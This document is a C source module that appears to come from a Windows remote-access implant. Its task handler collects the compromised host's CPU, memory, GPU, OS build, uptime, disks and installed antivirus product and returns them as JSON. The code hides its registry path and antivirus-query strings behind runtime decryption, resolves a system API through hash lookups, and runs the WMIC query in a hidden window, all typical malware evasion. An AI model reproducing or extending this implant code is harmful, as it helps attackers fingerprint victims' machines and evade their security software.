#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

static void json_escape_s(char *dst, size_t dst_len, const char *src) {
    size_t j = 0;
    for (size_t i = 0; src[i] && j + 6 < dst_len; i++) {
        unsigned char c = (unsigned char)src[i];
        if (c == '"')       { dst[j++] = '\\'; dst[j++] = '"'; }
        else if (c == '\\') { dst[j++] = '\\'; dst[j++] = '\\'; }
        else if (c == '\n') { dst[j++] = '\\'; dst[j++] = 'n'; }
        else if (c == '\r') { dst[j++] = '\\'; dst[j++] = 'r'; }
        else if (c == '\t') { dst[j++] = '\\'; dst[j++] = 't'; }
        else if (c < 0x20)  { j += snprintf(dst + j, dst_len - j, "\\u%04x", c); }
        else                { dst[j++] = c; }
    }
    dst[j] = '\0';
}

static void get_cpu_name(char *buf, size_t len) {
    HKEY hKey;
    buf[0] = '\0';
    char cpu_reg[64];
    obf_decrypt_to(OBF_REG_CPU, cpu_reg, sizeof(cpu_reg));
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            cpu_reg,
            0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        DWORD size = (DWORD)len;
        RegQueryValueExA(hKey, "ProcessorNameString", NULL, NULL, (LPBYTE)buf, &size);
        RegCloseKey(hKey);
    }
    if (buf[0] == '\0') strncpy(buf, "Unknown", len);
    // Trim leading/trailing spaces
    char *s = buf;
    while (*s == ' ') s++;
    if (s != buf) memmove(buf, s, strlen(s) + 1);
    char *e = buf + strlen(buf) - 1;
    while (e > buf && *e == ' ') *e-- = '\0';
}

static void get_gpu_name(char *buf, size_t len) {
    HKEY hKey;
    buf[0] = '\0';
    // Try common video adapter registry path
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000",
            0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        DWORD size = (DWORD)len;
        RegQueryValueExA(hKey, "DriverDesc", NULL, NULL, (LPBYTE)buf, &size);
        RegCloseKey(hKey);
    }
    if (buf[0] == '\0') strncpy(buf, "Unknown", len);
}

static void get_os_name(char *buf, size_t len) {
    typedef NTSTATUS (NTAPI *RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
    RTL_OSVERSIONINFOW vi;
    vi.dwOSVersionInfoSize = sizeof(vi);

    {
        RtlGetVersionFn fn = RESOLVE_API(HASH_NTDLL, HASH_RtlGetVersion, RtlGetVersionFn);
        if (fn && fn(&vi) == 0) {
            snprintf(buf, len, "Windows %lu.%lu Build %lu",
                     vi.dwMajorVersion, vi.dwMinorVersion, vi.dwBuildNumber);
            return;
        }
    }
    strncpy(buf, "Windows (unknown)", len);
}

void get_av_product(char *buf, size_t len) {
    // Use WMIC to query AV - 5 second timeout
    buf[0] = '\0';

    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE rd = NULL, wr = NULL;
    if (!CreatePipe(&rd, &wr, &sa, 0)) { strncpy(buf, "Unknown", len); return; }
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = wr;
    si.hStdError = wr;
    si.hStdInput = NULL;

    char cmdline[256];
    obf_decrypt_to(OBF_WMIC_AV, cmdline, sizeof(cmdline));
    BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    CloseHandle(wr);

    if (!ok) { CloseHandle(rd); strncpy(buf, "Unknown", len); return; }

    DWORD wait = WaitForSingleObject(pi.hProcess, 5000);
    if (wait == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 1000);
    }

    char tmp[1024] = {0};
    DWORD br;
    ReadFile(rd, tmp, sizeof(tmp) - 1, &br, NULL);
    tmp[br] = '\0';

    CloseHandle(rd);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    // Parse "displayName=..." lines
    char *p = strstr(tmp, "displayName=");
    if (p) {
        p += 12; // skip "displayName="
        char *end = p;
        while (*end && *end != '\r' && *end != '\n') end++;
        size_t name_len = (size_t)(end - p);
        if (name_len >= len) name_len = len - 1;
        memcpy(buf, p, name_len);
        buf[name_len] = '\0';
    } else {
        strncpy(buf, "None detected", len);
    }
}

int cmd_specs(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    // CPU
    char cpu_name[256];
    get_cpu_name(cpu_name, sizeof(cpu_name));

    SYSTEM_INFO sysinfo;
    GetNativeSystemInfo(&sysinfo);
    DWORD logical_cores = sysinfo.dwNumberOfProcessors;

    // Physical cores (via GetLogicalProcessorInformation)
    DWORD phys_cores = logical_cores;
    {
        DWORD buf_len = 0;
        GetLogicalProcessorInformation(NULL, &buf_len);
        if (buf_len > 0) {
            SYSTEM_LOGICAL_PROCESSOR_INFORMATION *buf =
                (SYSTEM_LOGICAL_PROCESSOR_INFORMATION *)malloc(buf_len);
            if (buf && GetLogicalProcessorInformation(buf, &buf_len)) {
                DWORD count = 0;
                DWORD entries = buf_len / sizeof(SYSTEM_LOGICAL_PROCESSOR_INFORMATION);
                for (DWORD i = 0; i < entries; i++) {
                    if (buf[i].Relationship == RelationProcessorCore)
                        count++;
                }
                if (count > 0) phys_cores = count;
            }
            free(buf);
        }
    }

    // RAM
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);
    double total_gb = (double)mem.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);
    double avail_gb = (double)mem.ullAvailPhys / (1024.0 * 1024.0 * 1024.0);

    // GPU
    char gpu_name[256];
    get_gpu_name(gpu_name, sizeof(gpu_name));

    // OS
    char os_name[256];
    get_os_name(os_name, sizeof(os_name));

    // Uptime
    ULONGLONG uptime_ms = GetTickCount64();
    DWORD up_days = (DWORD)(uptime_ms / 86400000ULL);
    DWORD up_hours = (DWORD)((uptime_ms % 86400000ULL) / 3600000ULL);
    DWORD up_mins = (DWORD)((uptime_ms % 3600000ULL) / 60000ULL);

    // AV
    char av_name[256];
    get_av_product(av_name, sizeof(av_name));

    // Disks (GetLogicalDriveStringsA + GetDiskFreeSpaceExA)
    char disk_json[4096] = "[";
    size_t dj_len = 1;
    int disk_count = 0;
    {
        char drives[256];
        DWORD dr = GetLogicalDriveStringsA(sizeof(drives), drives);
        if (dr > 0 && dr < sizeof(drives)) {
            char *d = drives;
            while (*d) {
                UINT type = GetDriveTypeA(d);
                if (type == DRIVE_FIXED || type == DRIVE_REMOVABLE) {
                    ULARGE_INTEGER free_bytes, total_bytes;
                    if (GetDiskFreeSpaceExA(d, NULL, &total_bytes, &free_bytes)) {
                        double total = (double)total_bytes.QuadPart / (1024.0 * 1024.0 * 1024.0);
                        double free_space = (double)free_bytes.QuadPart / (1024.0 * 1024.0 * 1024.0);
                        double used_pct = total > 0 ? ((total - free_space) / total) * 100.0 : 0;

                        char mount_esc[16];
                        json_escape_s(mount_esc, sizeof(mount_esc), d);

                        dj_len += snprintf(disk_json + dj_len, sizeof(disk_json) - dj_len,
                            "%s{\"mount\":\"%s\",\"total_gb\":%.1f,\"free_gb\":%.1f,\"used_pct\":%.1f}",
                            disk_count > 0 ? "," : "", mount_esc, total, free_space, used_pct);
                        disk_count++;
                    }
                }
                d += strlen(d) + 1;
            }
        }
    }
    dj_len += snprintf(disk_json + dj_len, sizeof(disk_json) - dj_len, "]");

    // Escape strings
    char cpu_esc[512], gpu_esc[512], os_esc[512], av_esc[512];
    json_escape_s(cpu_esc, sizeof(cpu_esc), cpu_name);
    json_escape_s(gpu_esc, sizeof(gpu_esc), gpu_name);
    json_escape_s(os_esc, sizeof(os_esc), os_name);
    json_escape_s(av_esc, sizeof(av_esc), av_name);

    // Build JSON output
    size_t out_cap = 4096;
    char *output = (char *)malloc(out_cap);
    if (!output) return -1;

    snprintf(output, out_cap,
        "{"
        "\"cpu\":\"%s\","
        "\"cores_physical\":%lu,"
        "\"cores_logical\":%lu,"
        "\"ram_total_gb\":%.1f,"
        "\"ram_available_gb\":%.1f,"
        "\"gpu\":\"%s\","
        "\"os\":\"%s\","
        "\"uptime_days\":%lu,"
        "\"uptime_hours\":%lu,"
        "\"uptime_minutes\":%lu,"
        "\"av\":\"%s\","
        "\"disks\":%s"
        "}",
        cpu_esc,
        (unsigned long)phys_cores,
        (unsigned long)logical_cores,
        total_gb, avail_gb,
        gpu_esc, os_esc,
        (unsigned long)up_days,
        (unsigned long)up_hours,
        (unsigned long)up_mins,
        av_esc,
        disk_json);

    result->success = true;
    result->output = output;
    return 0;
}
